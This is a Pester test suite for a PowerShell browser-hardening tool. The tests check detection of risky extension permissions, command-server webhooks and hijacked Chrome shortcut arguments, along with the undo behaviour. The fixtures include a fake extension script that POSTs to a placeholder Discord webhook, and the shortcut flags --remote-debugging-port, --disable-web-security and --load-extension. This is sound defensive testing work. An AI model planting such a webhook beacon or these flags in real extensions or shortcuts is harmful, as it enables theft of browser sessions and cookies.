#===========================================================================
# Tests - Invoke-KaanBrowserSessionShield & Undo-KaanBrowserSessionShield
#===========================================================================

BeforeAll {
    $script:repoRoot = (Resolve-Path (Join-Path $PSScriptRoot "..")).Path
    . (Join-Path $script:repoRoot "functions\public\Invoke-KaanBrowserSessionShield.ps1")
    . (Join-Path $script:repoRoot "functions\public\Undo-KaanBrowserSessionShield.ps1")
    function Write-KaanUiLog { param($Level, $Component, $Message) $null = $Level, $Component, $Message  }
    function Set-KaanPolicyBundle { [System.Diagnostics.CodeAnalysis.SuppressMessageAttribute('PSUseShouldProcessForStateChangingFunctions', '', Justification = 'Helper/test wrapper handles confirmation/DryRun explicitly or has no OS state mutation.')] param($BundleName, $Values, $Component, [switch]$DryRun); $null = $BundleName, $Values, $Component, $DryRun;  $true }
    function Restore-KaanPolicyBundle { param($BundleName, $Defaults, $Component, [switch]$DryRun); $null = $BundleName, $Defaults, $Component, $DryRun;  $true }
    . (Join-Path $script:repoRoot "functions\private\Save-KaanBrowserShortcutArguments.ps1")
    function Set-KaanSecureDirectory { [System.Diagnostics.CodeAnalysis.SuppressMessageAttribute('PSUseShouldProcessForStateChangingFunctions', '', Justification = 'Helper/test wrapper handles confirmation/DryRun explicitly or has no OS state mutation.')] param($Path, $Component, [switch]$DryRun); $null = $Path, $Component, $DryRun;  $true }
    function Test-KaanTrustedStateFile { param($Path); $null = $Path;  $true }
    # The record never goes to the real ProgramData from a test
    $script:shortcutState = Join-Path ([IO.Path]::GetTempPath()) ("kaan-test-{0}.json" -f [guid]::NewGuid().ToString('N'))
    function Get-KaanBrowserShortcutStatePath { $script:shortcutState }
}

AfterAll { Remove-Item -LiteralPath $script:shortcutState -Force -ErrorAction SilentlyContinue }

Describe "Invoke-KaanBrowserSessionShield extension analysis" {
    It "scans and detects dangerous permissions in manifest" {
        $tempExt = Join-Path $TestDrive "ChromeUserData\Default\Extensions\testext\1.0.0"
        $null = New-Item -ItemType Directory -Path $tempExt -Force
        $manifestJson = @{
            name = "Suspicious Extension"
            version = "1.0.0"
            permissions = @("webRequestBlocking", "cookies", "storage")
        } | ConvertTo-Json
        Set-Content -LiteralPath (Join-Path $tempExt "manifest.json") -Value $manifestJson -Encoding UTF8

        Mock Test-Path { $true } -ParameterFilter { $LiteralPath -like "*Chrome*" }
        Mock Get-ChildItem {
            @( [pscustomobject]@{ FullName = (Join-Path $tempExt "manifest.json") } )
        } -ParameterFilter { $Path -like "*Chrome*manifest.json" }

        $results = @(Invoke-KaanBrowserSessionShield -AuditShortcuts:$false)
        $suspicious = $results | Where-Object { $_.ExtensionName -eq "Suspicious Extension" }
        $suspicious | Should -Not -BeNullOrEmpty
        $suspicious.RiskLevel | Should -Be "Yuksek Risk"
        $suspicious.HighRiskPermissions | Should -Match "webRequestBlocking"
    }

    It "detects C2 webhooks in deep script scan" {
        $tempExt = Join-Path $TestDrive "EdgeUserData\Default\Extensions\c2ext\1.0.0"
        $null = New-Item -ItemType Directory -Path $tempExt -Force
        $manifestJson = @{
            name = "Malicious Grabber"
            version = "1.0.0"
            permissions = @("cookies")
        } | ConvertTo-Json
        Set-Content -LiteralPath (Join-Path $tempExt "manifest.json") -Value $manifestJson -Encoding UTF8
        Set-Content -LiteralPath (Join-Path $tempExt "background.js") -Value "fetch('https://discord.com/api/webhooks/123/abc', {method:'POST'});" -Encoding UTF8

        Mock Test-Path { $true } -ParameterFilter { $LiteralPath -like "*Edge*" }
        Mock Get-ChildItem {
            @( [pscustomobject]@{ FullName = (Join-Path $tempExt "manifest.json") } )
        } -ParameterFilter { $Path -like "*Edge*manifest.json" }
        Mock Get-ChildItem {
            @( [pscustomobject]@{ FullName = (Join-Path $tempExt "background.js"); Name = "background.js" } )
        } -ParameterFilter { $Filter -eq "*.js" }

        $results = @(Invoke-KaanBrowserSessionShield -DeepScriptScan -AuditShortcuts:$false)
        $grabber = $results | Where-Object { $_.ExtensionName -eq "Malicious Grabber" }
        $grabber | Should -Not -BeNullOrEmpty
        $grabber.RiskLevel | Should -Be "Kritik Tehdit"
        $grabber.SuspiciousFindings | Should -Match "Webhook"
    }
}

Describe "Invoke-KaanBrowserSessionShield hardening and undo" {
    It "triggers Set-KaanPolicyBundle on -Harden" {
        Mock Set-KaanPolicyBundle { $true }
        Invoke-KaanBrowserSessionShield -Harden -AuditShortcuts:$false | Out-Null
        Should -Invoke -CommandName Set-KaanPolicyBundle -Times 1 -ParameterFilter { $BundleName -eq "Browser_SessionShield" }
    }

    It "delegates undo to Undo-KaanBrowserSessionShield on -Undo" {
        Mock Restore-KaanPolicyBundle { $true }
        Invoke-KaanBrowserSessionShield -Undo | Should -BeTrue
        Should -Invoke -CommandName Restore-KaanPolicyBundle -Times 1 -ParameterFilter { $BundleName -eq "Browser_SessionShield" }
    }

    It "Undo-KaanBrowserSessionShield restores policy bundle" {
        Mock Restore-KaanPolicyBundle { $true }
        Undo-KaanBrowserSessionShield | Should -BeTrue
        Should -Invoke -CommandName Restore-KaanPolicyBundle -Times 1 -ParameterFilter { $BundleName -eq "Browser_SessionShield" }
    }
}
# A fake WScript.Shell hands out one Chrome shortcut; browser profiles are reported missing, so the
# extension scan reads nothing on the machine running the tests.
Describe "Invoke-KaanBrowserSessionShield shortcut audit" {
    BeforeEach {
        $script:shortcut = [pscustomobject]@{ TargetPath = 'C:\Program Files\Google\Chrome\Application\chrome.exe'; Arguments = ''; Saved = 0 }
        $script:shortcut | Add-Member -MemberType ScriptMethod -Name Save -Value { $this.Saved++ }
        $script:fakeShell = [pscustomobject]@{}
        $script:fakeShell | Add-Member -MemberType ScriptMethod -Name CreateShortcut -Value { param($Path); $null = $Path;  $script:shortcut }
        Mock New-Object { $script:fakeShell } -ParameterFilter { $ComObject -eq 'WScript.Shell' }
        Mock Test-Path { $false } -ParameterFilter { $LiteralPath -like '*User Data*' }
        Mock Get-ChildItem { [pscustomobject]@{ FullName = 'C:\Users\u\Desktop\Chrome.lnk'; Name = 'Chrome.lnk' } } -ParameterFilter { $Filter -eq '*.lnk' }
        Mock Set-KaanPolicyBundle { $true }
        Mock Write-KaanUiLog { }
        $script:shortcutState = Join-Path $TestDrive ("browser-shortcuts-{0}.json" -f [guid]::NewGuid().ToString('N'))
        Mock Test-Path { $true } -ParameterFilter { $LiteralPath -like '*.lnk' }
        Set-Variable -Name 'sync' -Scope Global -Value ([hashtable]::Synchronized(@{ DryRun = $false }))
    }

    AfterEach { Remove-Variable -Name sync -Scope Global -ErrorAction SilentlyContinue }

    It "flags '<Arguments>' under tr-TR as well" -TestCases @(
        @{ Arguments = '--REMOTE-DEBUGGING-PORT=9222' }
        @{ Arguments = '--DISABLE-WEB-SECURITY' }
        @{ Arguments = '--Load-Extension=C:\x' }
    ) {
        $script:shortcut.Arguments = $Arguments
        $savedCulture = [System.Threading.Thread]::CurrentThread.CurrentCulture
        try {
            [System.Threading.Thread]::CurrentThread.CurrentCulture = [System.Globalization.CultureInfo]::GetCultureInfo('tr-TR')
            $findings = @(Invoke-KaanBrowserSessionShield | Where-Object { $_.HighRiskPermissions -eq 'Shortcut Hijacking' })
        } finally {
            [System.Threading.Thread]::CurrentThread.CurrentCulture = $savedCulture
        }

        $findings.Count | Should -BeGreaterThan 0
    }

    It "strips an upper-case debugging port when hardening under tr-TR" {
        $script:shortcut.Arguments = '--REMOTE-DEBUGGING-PORT=9222 --profile-directory=Default'
        $savedCulture = [System.Threading.Thread]::CurrentThread.CurrentCulture
        try {
            [System.Threading.Thread]::CurrentThread.CurrentCulture = [System.Globalization.CultureInfo]::GetCultureInfo('tr-TR')
            Invoke-KaanBrowserSessionShield -Harden | Out-Null
        } finally {
            [System.Threading.Thread]::CurrentThread.CurrentCulture = $savedCulture
        }

        $script:shortcut.Arguments | Should -Be '--profile-directory=Default'
    }

    It "records the original arguments before stripping them, and the undo puts them back" {
        $script:shortcut.Arguments = '--remote-debugging-port=9222 --profile-directory=Dev'

        Invoke-KaanBrowserSessionShield -Harden | Out-Null
        $script:shortcut.Arguments | Should -Be '--profile-directory=Dev'

        Undo-KaanBrowserSessionShield | Should -BeTrue
        $script:shortcut.Arguments | Should -Be '--remote-debugging-port=9222 --profile-directory=Dev'
        Test-Path -LiteralPath $script:shortcutState | Should -BeFalse
    }

    It "keeps the first original when hardening runs twice" {
        $script:shortcut.Arguments = '--remote-debugging-port=9222'
        Invoke-KaanBrowserSessionShield -Harden | Out-Null
        $script:shortcut.Arguments = '--disable-web-security'
        Invoke-KaanBrowserSessionShield -Harden | Out-Null

        @((Get-Content -LiteralPath $script:shortcutState -Raw | ConvertFrom-Json)) | ForEach-Object Arguments | Should -Be @('--remote-debugging-port=9222')
    }

    It "leaves the shortcut alone when its original cannot be recorded" {
        Mock Set-KaanSecureDirectory { $false }
        $script:shortcut.Arguments = '--remote-debugging-port=9222'

        Invoke-KaanBrowserSessionShield -Harden | Out-Null

        $script:shortcut.Arguments | Should -Be '--remote-debugging-port=9222'
        $script:shortcut.Saved | Should -Be 0
    }
}
